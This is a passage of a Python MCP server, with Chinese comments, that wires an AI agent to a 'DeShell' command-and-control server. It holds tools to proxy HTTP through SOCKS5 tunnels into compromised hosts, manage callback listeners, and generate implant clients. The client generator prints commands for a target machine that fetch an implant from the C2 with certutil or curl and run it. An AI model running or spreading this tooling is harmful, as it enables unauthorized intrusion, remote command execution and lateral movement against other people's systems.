        return f"❌ 端口 {port} 没有活跃隧道，请先 vshell_start_socks5"

    # Build curl command（异步子进程，避免阻塞 MCP 事件循环）
    marker = "__PDSTZ_HTTP_CODE__:"
    cmd = [
        "curl", "-s", "-S", "--socks5", f"127.0.0.1:{port}",
        "-X", method, "--max-time", str(timeout),
        "-w", f"\n{marker}%{{http_code}}",
    ]

    if headers:
        for line in headers.strip().split("\n"):
            line = line.strip()
            if line:
                cmd.extend(["-H", line])

    if data and method in ("POST", "PUT", "PATCH"):
        cmd.extend(["--data", data])

    cmd.append(url)

    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
    except FileNotFoundError:
        return "❌ curl 命令未找到，请安装 curl"

    try:
        raw_out, raw_err = await asyncio.wait_for(proc.communicate(), timeout=timeout + 5)
    except asyncio.TimeoutError:
        try:
            proc.kill()
            await proc.wait()
        except Exception:
            pass
        return f"⏱️ curl 超时 (>{timeout}s)"

    stdout = raw_out.decode("utf-8", errors="replace") if raw_out else ""
    stderr = raw_err.decode("utf-8", errors="replace") if raw_err else ""
    body, http_code = stdout, ""
    idx = stdout.rfind(marker)
    if idx >= 0:
        body = stdout[:idx]
        http_code = stdout[idx + len(marker):].strip()
    body = body.rstrip("\n")

    returncode = proc.returncode
    if returncode == 0 and http_code and http_code != "000":
        status = f"HTTP {http_code}"
    elif returncode == 7:
        status = "❌ 连接失败 (curl 7) — 目标不可达"
    elif returncode == 28:
        status = "⏱️ 超时 (curl 28)"
    else:
        status = f"exit_code={returncode} (http_code={http_code or 'n/a'})"
    output = body or stderr or "(无输出)"
    return f"=== 隧道请求结果 (port={port}, {method} {url}) ===\n{status}\n\n{output[:6000]}"


@mcp.tool()
async def vshell_list_tunnels() -> str:
    """列出所有活跃的 SOCKS5 隧道。"""
    states = _list_tunnels()
    if not states:
        return "没有活跃的 SOCKS5 隧道"

    lines = ["端口 | Agent ID | Tunnel ID | 创建时间 | 状态"]
    lines.append("-" * 60)
    for s in states:
        created = time.strftime("%H:%M:%S", time.localtime(s.created_at))
        lines.append(f"{s.port:>5} | #{s.client_id:<7} | #{s.tunnel_id:<9} | {created} | ✅ 活跃")
    return "\n".join(lines)


# ==================== Listener Management ====================

@mcp.tool()
async def vshell_list_listeners() -> str:
    """列出所有监听器配置（用于客户端生成时选择回连地址）。"""
    resp = await _c2_post("/api/listener/list", {"page": 1, "pageSize": 50})
    items = resp.get("result", {}).get("items", [])
    if not items:
        return "没有配置监听器"

    lines = ["ID | 模式 | 监听地址 | 连接地址(客户端回连) | 状态"]
    lines.append("-" * 90)
    for l in items:
        flag = "✅" if l.get("Status") else "❌"
        lines.append(
            f"{l['Id']:>3} | {l.get('Mode',''):<5} | {l.get('ListenAddr',''):<15} "
            f"| {l.get('ConnectAddr',''):<30} | {flag}"
        )
    lines.append(f"\n总计: {resp['result']['total']} 个监听器")
    lines.append("💡 客户端生成时会使用监听器的 ConnectAddr 作为回连地址")
    return "\n".join(lines)


@mcp.tool()
async def vshell_add_listener(
    mode: str = "tcp",
    listen_addr: str = "0.0.0.0:8084",
    connect_addr: str = "",
    remark: str = "",
) -> str:
    """新增监听器配置（用于客户端生成）。

    Args:
        mode: 连接模式 (tcp/ws)
        listen_addr: 服务端监听地址
        connect_addr: 客户端回连地址（留空自动从 listen_addr 推导）
        remark: 备注
    """
    body = {"Mode": mode, "ListenAddr": listen_addr, "Remark": remark}
    if connect_addr:
        body["ConnectAddr"] = connect_addr

    resp = await _c2_post("/api/listener/add", body)
    if _resp_ok(resp):
        return f"✅ 监听器已添加 (ID={resp.get('id')})"
    return f"❌ 添加失败: {resp}"


@mcp.tool()
async def vshell_edit_listener(
    listener_id: int,
    connect_addr: str = "",
    mode: str = "",
    listen_addr: str = "",
    remark: str = "",
) -> str:
    """编辑监听器配置（主要改 ConnectAddr 客户端回连地址）。

    Args:
        listener_id: 监听器 ID
        connect_addr: 新的客户端回连地址（如 "192.168.80.1:8084"）
        mode: 连接模式
        listen_addr: 服务端监听地址
        remark: 备注
    """
    body = {"Id": listener_id}
    if connect_addr:
        body["ConnectAddr"] = connect_addr
    if mode:
        body["Mode"] = mode
    if listen_addr:
        body["ListenAddr"] = listen_addr
    if remark:
        body["Remark"] = remark

    resp = await _c2_post("/api/listener/edit", body)
    if _resp_ok(resp):
        msg = f"✅ 监听器 #{listener_id} 已更新"
        if connect_addr:
            msg += f"\n  📡 回连地址: {connect_addr}"
        return msg
    return f"❌ 更新失败: {resp}"


@mcp.tool()
async def vshell_gen_client(listener_id: int) -> str:
    """生成内嵌指定监听器配置的客户端，返回下载命令。

    Args:
        listener_id: 监听器 ID（用 vshell_list_listeners 查看）
    """
    resp = await _c2_post("/api/listener/list", {"page": 1, "pageSize": 50})
    items = resp.get("result", {}).get("items", [])
    listener = next((l for l in items if l["Id"] == listener_id), None)
    if not listener:
        return f"❌ 监听器 #{listener_id} 不存在"

    connect_addr = listener.get("ConnectAddr", "")
    remark = listener.get("Remark", "unnamed")

    download_url = f"{VSHELL_URL}/api/download/stageless?id={listener_id}&arch=windows_amd64"
    auth_header = f"Authorization: Bearer {VSHELL_TOKEN}"

    return (
        f"✅ 监听器 #{listener_id} [{remark}]\n"
        f"  📡 回连地址: {connect_addr}\n"
        f"  📥 下载 URL: {download_url}\n\n"
        f"在目标机器上执行下载:\n"
        f"  certutil -urlcache -f \"{download_url}\" %TEMP%\\client.exe\n"
        f"  %TEMP%\\client.exe\n\n"
        f"或者用 curl:\n"
        f"  curl -s -H \"{auth_header}\" -o client.exe \"{download_url}\" && ./client.exe"
    )


@mcp.tool()
async def vshell_server_info() -> str:
    """获取 DeShell C2 服务器摘要信息（在线数、监听器数等）。"""
    try:
        info = await _c2_get("/api/dashboard/info")
        result = info.get("result", {})
        return (
            f"✅ DeShell C2 运行中\n"
            f"  🌐 地址: {VSHELL_URL}\n"
            f"  🖥️ 监听器: {result.get('listeners', 0)} 个\n"
            f"  🟢 在线监听器: {result.get('onlineListeners', 0)} 个\n"
            f"  💡 可用工具: vshell_list_clients, vshell_exec_cmd, "
            f"vshell_start_socks5, vshell_tunnel_curl, vshell_deploy_tool 等"
        )
    except Exception as e:
        return f"❌ 无法连接到 DeShell C2 ({VSHELL_URL}): {e}"


# ============================================================
# Helper
# ============================================================

def _find_free_port() -> int:
    """Find a free TCP port on localhost."""
    import socket
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


# ============================================================
# Entry point
# ============================================================

def main():
    mcp.run()


if __name__ == "__main__":
    main()
